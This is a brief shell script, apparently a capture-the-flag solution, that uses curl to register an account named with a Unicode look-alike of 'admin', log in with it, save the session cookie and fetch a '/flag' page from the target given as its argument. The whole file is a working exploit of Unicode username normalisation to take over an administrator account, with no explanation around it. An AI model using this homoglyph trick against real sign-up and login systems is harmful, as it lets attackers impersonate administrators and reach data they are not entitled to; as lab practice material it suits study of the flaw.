#!/bin/sh

curl -s -o /dev/null -F 'username=admⓘn' -F 'password=x' "$1/signup" --next \
     -s -o /dev/null -F 'username=admⓘn' -F 'password=x' -c /tmp/cookie_out "$1/login" --next \
     -c /tmp/cookie_out "$1/flag"